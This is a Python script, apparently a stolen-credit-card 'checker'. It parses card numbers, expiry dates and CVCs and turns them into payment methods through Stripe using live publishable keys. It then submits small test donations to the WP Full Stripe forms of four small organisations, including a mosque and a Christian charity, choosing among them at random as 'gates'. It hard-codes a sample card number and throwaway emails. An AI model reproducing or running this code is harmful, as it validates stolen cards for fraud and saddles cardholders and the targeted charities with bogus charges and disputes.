import requests
import random
import json

# ------------------- Gate 1 -------------------
def gate1(ccx):
    ccx = ccx.strip()
    n = ccx.split("|")[0]
    mm = ccx.split("|")[1]
    yy = ccx.split("|")[2]
    cvc = ccx.split("|")[3]
    if "20" in yy:
        yy = yy.split("20")[1]

    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
    }

    data = f'type=card&billing_details[name]=Sakura&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=NA&muid=NA&sid=NA&pasted_fields=number&payment_user_agent=stripe.js%2Ff4aa9d6f0f%3B+stripe-js-v3%2Ff4aa9d6f0f%3B+card-element&key=pk_live_KDmGoc7YctPDhgk2BezCtKu1'
    response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
    pm = response.json()['id']

    headers2 = {
        'authority': 'www.vivinspire.ie',
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': 'https://www.vivinspire.ie',
        'referer': 'https://www.vivinspire.ie/payments/',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
        'x-requested-with': 'XMLHttpRequest',
    }

    data2 = {
        'action': 'wp_full_stripe_inline_payment_charge',
        'wpfs-form-name': 'Payment1',
        'wpfs-form-get-parameters': '%7B%7D',
        'wpfs-custom-amount-unique': '1',
        'wpfs-card-holder-name': 'Sakura',
        'wpfs-card-holder-email': 'ryaye6159@gmail.com',
        'wpfs-custom-input[]': '1',
        'wpfs-stripe-payment-method-id': pm,
    }
    response2 = requests.post('https://www.vivinspire.ie/wp-admin/admin-ajax.php', headers=headers2, data=data2)
    return response2.json().get('message', response2.text)

# ------------------- Gate 2 -------------------
def gate2(ccx):
    ccx = ccx.strip()
    n = ccx.split("|")[0]
    mm = ccx.split("|")[1]
    yy = ccx.split("|")[2]
    cvc = ccx.split("|")[3]
    if "20" in yy:
        yy = yy.split("20")[1]

    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
    }
    data = f'type=card&billing_details[name]=Sakura&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=NA&muid=NA&sid=NA&payment_user_agent=stripe.js%2Fc264a67020%3B+stripe-js-v3%2Fc264a67020%3B+card-element&key=pk_live_elzPHGYjH2mr8aR71OFcfEg000ha2pNIVQ'
    response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
    pm = response.json()['id']

    headers2 = {
        'authority': 'www.toledomasjid.com',
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': 'https://www.toledomasjid.com',
        'referer': 'https://www.toledomasjid.com/monthlydonation/',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
        'x-requested-with': 'XMLHttpRequest',
    }
    data2 = {
        'action': 'wp_full_stripe_inline_donation_charge',
        'wpfs-form-name': 'testdonation',
        'wpfs-form-get-parameters': '%7B%7D',
        'wpfs-custom-amount': 'other',
        'wpfs-custom-amount-unique': '1',
        'wpfs-donation-frequency': 'monthly',
        'wpfs-card-holder-email': 'zerocarder703@gmail.com',
        'wpfs-card-holder-name': 'Sakura',
        'wpfs-stripe-payment-method-id': pm,
    }
    response2 = requests.post('https://www.toledomasjid.com/wp-admin/admin-ajax.php', headers=headers2, data=data2)
    return response2.json().get('message', response2.text)

# ------------------- Gate 3 -------------------
def gate3(ccx):
    ccx = ccx.strip()
    n = ccx.split("|")[0]
    mm = ccx.split("|")[1]
    yy = ccx.split("|")[2]
    cvc = ccx.split("|")[3]
    if "20" in yy:
        yy = yy.split("20")[1]

    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
    }
    data = f'type=card&billing_details[name]=Sakura&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=NA&muid=NA&sid=NA&pasted_fields=number&payment_user_agent=stripe.js%2F83c85f9ea0%3B+stripe-js-v3%2F83c85f9ea0%3B+card-element&key=pk_live_51LqLrcKuYyCGsqVmBqB3jxUQeCs9GCzZG82Y0qXBJdE6WyvpXeKTBGpJ0xv0ObkWN98nTCwHInf77IpJv5Ka1ZEk00zcyPxtd9'
    response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
    pm = response.json()['id']

    headers2 = {
        'authority': 'mauritaniancommunity-dmv-usa.org',
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': 'https://mauritaniancommunity-dmv-usa.org',
        'referer': 'https://mauritaniancommunity-dmv-usa.org/membership-donations/',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
        'x-requested-with': 'XMLHttpRequest',
    }
    data2 = {
        'action': 'wp_full_stripe_inline_donation_charge',
        'wpfs-form-name': 'Dmv',
        'wpfs-form-get-parameters': '%7B%7D',
        'wpfs-custom-amount': 'other',
        'wpfs-custom-amount-unique': '0.5',
        'wpfs-donation-frequency': 'one-time',
        'wpfs-card-holder-email': 'ryaye6159@gmail.com',
        'wpfs-card-holder-name': 'Sakura',
        'wpfs-stripe-payment-method-id': pm,
    }
    response2 = requests.post('https://mauritaniancommunity-dmv-usa.org/wp-admin/admin-ajax.php', headers=headers2, data=data2)
    return response2.text

# ------------------- Gate 4 -------------------
def gate4(ccx):
    ccx = ccx.strip()
    n = ccx.split("|")[0]
    mm = ccx.split("|")[1]
    yy = ccx.split("|")[2]
    cvc = ccx.split("|")[3]
    if "20" in yy:
        yy = yy.split("20")[1]

    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
    }
    data = f'type=card&billing_details[name]=Sakura&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=NA&muid=NA&sid=NA&payment_user_agent=stripe.js%2F882aee1fe0%3B+stripe-js-v3%2F882aee1fe0%3B+card-element&key=pk_live_51MrJUoFYWOfRAL36tEpAYV8qK1PEbiqp3QXs3wjZTLCImyIh2mmkYi8nW2tZBVvfgZG7UVaurtWfwkigqQAD6KJg00VB6fcBoS'
    response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
    pm = response.json()['id']

    cookies = {
        'cookieyes-consent': 'consentid:U2xJbm9pU0JsQXdjMlk3UW94dG5mUjlyZHoyc204dE8,consent:yes,action:yes,necessary:yes,functional:yes,analytics:yes,performance:yes,advertisement:yes',
        '__stripe_mid': '8ed37343-5b15-4847-af42-98bfd05c715b027e96',
        '__stripe_sid': 'b3b2f061-20af-428e-99d8-07de689475fbcacadf',
    }
    headers2 = {
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': 'https://christiantvireland.ie',
        'Referer': 'https://christiantvireland.ie/donate/',
        'User-Agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 Chrome/107.0.0.0 Mobile Safari/537.36',
        'X-Requested-With': 'XMLHttpRequest',
    }
    data2 = {
        'action': 'wp_full_stripe_inline_donation_charge',
        'wpfs-form-name': 'website_donation',
        'wpfs-form-get-parameters': '%7B%7D',
        'wpfs-custom-amount': 'other',
        'wpfs-custom-amount-unique': '0.5',
        'wpfs-donation-frequency': 'one-time',
        'wpfs-card-holder-email': 'ryaye6159@gmail.com',
        'wpfs-card-holder-name': 'Sakura',
        'wpfs-stripe-payment-method-id': pm,
    }
    response2 = requests.post('https://christiantvireland.ie/wp-admin/admin-ajax.php', cookies=cookies, headers=headers2, data=data2)
    return response2.json().get('message', response2.text)

# ------------------- MAIN: Random Gate -------------------
def Tele(ccx):
    gates = [gate1, gate2, gate3, gate4]
    selected_gate = random.choice(gates)
    print(f"[Random] Using Gate {gates.index(selected_gate)+1}")
    return selected_gate(ccx)

# ------------------- Example usage -------------------
if __name__ == "__main__":
    cc_input = "4867960080757221|07|30|408"
    result = Tele(cc_input)
    print("Result:", result)